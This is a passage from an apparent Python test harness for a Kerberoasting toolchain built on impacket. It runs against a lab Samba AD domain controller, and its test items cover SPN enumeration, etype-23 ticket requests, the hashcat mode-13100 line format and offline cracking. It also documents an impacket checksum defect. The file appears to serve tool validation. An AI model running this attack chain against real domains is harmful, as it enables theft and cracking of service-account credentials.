        "import sys; sys.path.insert(0, %r);"
        "from impacket.krb5.crypto import make_checksum;"
        "from impacket.krb5 import constants;"
        "k = b'0'*16;"
        "import hashlib;"
        "print(make_checksum(-138, _k(k), 6, b'x'))"
        % IMPACKET_SITE)
    # impacket's make_checksum takes a Key object, so build one.
    code = (
        "import sys; sys.path.insert(0, %r);"
        "from impacket.krb5.crypto import make_checksum, Key;"
        "k = Key(23, b'0'*16);"
        "a = make_checksum(-138, k, 6, b'x');"
        "b = make_checksum(-138, k, 10, b'x');"
        "print('DIFFER' if a != b else 'SAME')" % IMPACKET_SITE)
    try:
        p = subprocess.run([IMPACKET_PY, "-c", code], capture_output=True,
                           text=True, timeout=120)
    except (OSError, subprocess.SubprocessError) as ex:
        return None, "could not run the impacket python: %s" % ex
    if p.returncode != 0:
        return None, (p.stderr or "").strip()[-300:]
    out = p.stdout.strip()
    if out == "DIFFER":
        return True, None
    if out == "SAME":
        return False, "impacket's make_checksum ignores the key usage"
    return None, "unexpected output %r" % out[:80]


def register(item):
    """Register the G4 Impacket-toolchain items.

    The names are written out LITERALLY, one `item("...")` call per
    item, because the gap tracker's `test_names()` discovers the
    suite's test names by scanning the case sources for exactly that
    shape.  A loop over a list of tuples registers the items with the
    runner but is INVISIBLE to the tracker -- and a gap that names a
    test the tracker cannot see cannot be closed.
    """
    item("g4.impacket.toolchain.is.ready", "G4",
         "the whole Impacket/AD chain measured against a real AD DC: "
         "impacket 0.13.1 imports and its --help works, the DC comes up "
         "with NO Docker secret, impacket enumerates the SPNs, a "
         "RFC 4120-corrected TGS-REQ gets an etype-23 ticket, and "
         "hashcat cracks it offline",
         toolchain_is_ready)
    item("g4.impacket.blocker.is.false", "G4",
         "the recorded blocker (a Docker secret for the admin password) "
         "is disproved: a Docker secret is a swarm object and this node "
         "is not a swarm manager, and the DC provisions anyway",
         blocker_is_false)
    item("g4.impacket.tgs.checksum.is.rfc4120", "G4",
         "RFC 4120 5.2.7.1: the authenticator's checksum is over the "
         "KDC-REQ-BODY's content octets with key usage 6, measured "
         "against the DC: the content is accepted and the tagged body "
         "is rejected",
         tgs_checksum_is_rfc4120)
    item("g4.impacket.line.format.is.exact", "G4",
         "the hashcat mode-13100 line's exact layout, including the '*' "
         "that prefixes the user name and suffixes the service name, "
         "checked against impacket's own format string",
         line_format_is_exact)
    item("g4.impacket.impacket.cannot.roast", "G4",
         "the defect that made the toolchain not ready is demonstrated: "
         "stock impacket 0.13.1's getKerberosTGS builds an authenticator "
         "with no cksum field and Samba refuses it with "
         "KRB_AP_ERR_INAPP_CKSUM",
         impacket_cannot_roast)
    item("g4.impacket.bad.input.exits.clean", "G4",
         "missing, empty and malformed input each exit non-zero with a "
         "message and no traceback",
         bad_input_exits_clean)
    item("g4.impacket.has.teeth", "G4",
         "each guard FAILS when the property it claims is removed, by "
         "mutating a COPY of the tool: FIVE teeth",
         has_teeth)
